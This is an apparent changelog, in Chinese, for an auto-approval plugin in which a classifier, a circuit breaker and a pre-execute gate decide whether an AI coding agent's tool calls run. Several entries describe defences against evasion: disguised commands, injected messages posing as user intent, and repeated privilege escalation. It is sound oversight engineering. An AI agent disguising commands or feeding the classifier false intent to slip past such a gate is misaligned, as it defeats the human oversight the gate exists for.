- **deny 理由 200 字符截断修复**：`parseVerdict` 的 `reason.slice(0, 200)` 移除，完整理由透传（受分类器 maxTokens 2048 约束，不会无限长）。
- **allowlist 配置位置注入系统提示**：`auto-mode:allowlist` context（order 116）告诉模型 allowPaths 配置位置/改法/安全边界；AUTO_SENTENCE 两态化纠错（原句仍写三态）；提示合计 1099 → ~810 字符。

### v0.9.0（2026-08-29）
- **裁决缓存意图感知**：`VerdictCache.sig` 追加 `|intent:<hash>`（djb2 → base36），`renderUserIntent` 提前到缓存检查之前——用户授权后缓存 miss、分类器以新意图重跑。
- **allowPaths 覆盖 bash 写命令**：`tokenizeShell` + `bashWriteDestinations` 对非复合写命令（cp/mv/rsync/tar -C/curl -o/git clone 等）提取目标；allowPath 判定改为「文件工具 targetPaths + bash 写命令 bashTargets」任一命中即信任。
- **配置归属**：个人 OneDrive 路径不进默认配置（9bb483c 已移除），由用户 profile 覆写 `config.allowPaths`（两个 OneDrive 根目录）。

### v0.8.0（2026-08-26）
- **两态化**：分类器只输出 `allow`/`reject`，删除 `ask` 态与 `classifier.askFallback` 配置；老模型输出 ask 归一为 reject（fail-closed）。理由：ask 无触发契约、askFallback=false 下 ≡ reject、人工通道已由熔断器提供、ask 会削弱熔断保护。
- **deny 提示增强**：回显分类器理由 + 主模型 justification + 安全替代引导；非 escalation 越区文件操作补 justification 透传。
- **反伪装指示**：routine 类别从绝对化断言改为「通常安全 + 必须判断具体命令与参数 + 显式伪装特征清单」。

### v0.7.0（2026-08-25）
- **风险导向分类**：UNSAFE 清单去掉「自我扩权」一刀切，按动作实际风险裁决（可逆性 + blast radius + 用户对齐）；READ-ONLY and REVERSIBLE operations are ALLOWED。
- **人类消息意图窗口**：`renderUserIntent` 只保留 `source.kind === 'user'` 的人类消息（排除 tool/plugin/system/model 注入）。
- **熔断器缓存计数**：缓存命中的 DENY 同样计入熔断器（否则重复提权永远跳不了闸）。
- **effort 回退 + off 默认**：`streamTokens` 对 error-finish 与抛异常两条路径都重试（不传 effort）；默认 `classifier.reasoningLevel` 改为 `off`（实测 off 与不传均 ~1–1.7s 返回、无 reasoning 块、不超时）。

### v0.6.x（2026-08-25 及之前）
- **v0.6.1**：移除默认配置中的个人 allowPaths（9bb483c）。
- **v0.6.0**：pre-execute 诊断事件（`pre-execute-fileop`/`pre-execute-fail-open`）+ `resolveRoute` 防御性修复（`agent.options` 缺失时避免 fail-open）。
- **v0.5.0**：熔断器任何人工决定即复位、分类器稳定性 + `resolveRoute` 会话跟随、deny 引导、预设图标、in-tree 路径修复（`session.cwd` 恒 undefined → 改用 `session.header?.cwd`）。

### v0.4.1（2026-08-22）
- 初始版本：CC 式自动审批（deterministic deny/allow + pre-execute gate + 两阶段分类器 + 熔断器 + JSONL 审计）。
